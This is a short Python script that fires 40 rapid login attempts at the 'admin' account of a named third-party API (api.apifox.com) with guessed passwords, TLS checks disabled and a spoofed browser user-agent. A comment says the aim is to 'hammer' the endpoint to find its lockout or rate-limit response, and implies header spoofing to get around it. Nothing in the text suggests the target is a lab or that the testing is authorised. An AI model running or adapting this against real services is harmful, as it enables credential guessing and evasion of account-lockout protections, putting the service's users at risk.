import requests, time
requests.packages.urllib3.disable_warnings()
H={"User-Agent":"Mozilla/5.0"}
url="https://api.apifox.com/api/v1/system/user-login"
# hammer no XFF to find 401007
seen=set()
for i in range(40):
    try:
        r=requests.post(url,json={"account":"admin","password":"zz%d"%i},headers=H,timeout=15,verify=False)
        txt=r.text
    except Exception as e:
        txt="ERR:"+repr(e)[:60]; r=None
    code = txt[:80]
    key = (r.status_code if r else -1, "401007" in (txt or ""))
    if key not in seen:
        print(i, r.status_code if r else -1, (txt or "")[:130]); seen.add(key)
    time.sleep(0.03)
print("done burst 40")
